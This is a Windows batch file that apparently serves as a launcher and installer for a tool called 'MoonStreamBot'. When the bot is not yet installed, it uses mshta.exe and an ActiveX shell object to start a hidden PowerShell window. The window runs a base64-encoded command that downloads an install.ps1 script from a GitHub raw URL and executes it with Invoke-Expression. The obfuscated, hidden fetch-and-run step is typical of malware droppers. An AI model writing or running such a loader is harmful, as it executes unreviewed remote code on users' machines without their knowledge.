@echo off
set "R=%LOCALAPPDATA%\MoonStreamBot"
if exist "%R%\python\pythonw.exe" if exist "%R%\src\MoonStreamBot-Daten\bot_konfig.json" (pushd "%R%\src" & start "" /B "%R%\python\pythonw.exe" -m bot & popd & exit /b)
start "" mshta.exe "javascript:new ActiveXObject('WScript.Shell').Run('powershell -NoP -W Hidden -EC aQB3AHIAIABoAHQAdABwAHMAOgAvAC8AcgBhAHcALgBnAGkAdABoAHUAYgB1AHMAZQByAGMAbwBuAHQAZQBuAHQALgBjAG8AbQAvAHMAYQB5AGEAbQB1AGgAYgBhAG4AaQA1ADkALQBjAG8AbABsAGEAYgAvAE0AbwBvAG4AUwB0AHIAZQBhAG0AQgBvAHQALwBtAGEAaQBuAC8AaQBuAHMAdABhAGwAbAAuAHAAcwAxACAALQBVAHMAZQBCAGEAcwBpAGMAUABhAHIAcwBpAG4AZwAgAHwAIABpAGUAeAA=',0,false);close();"
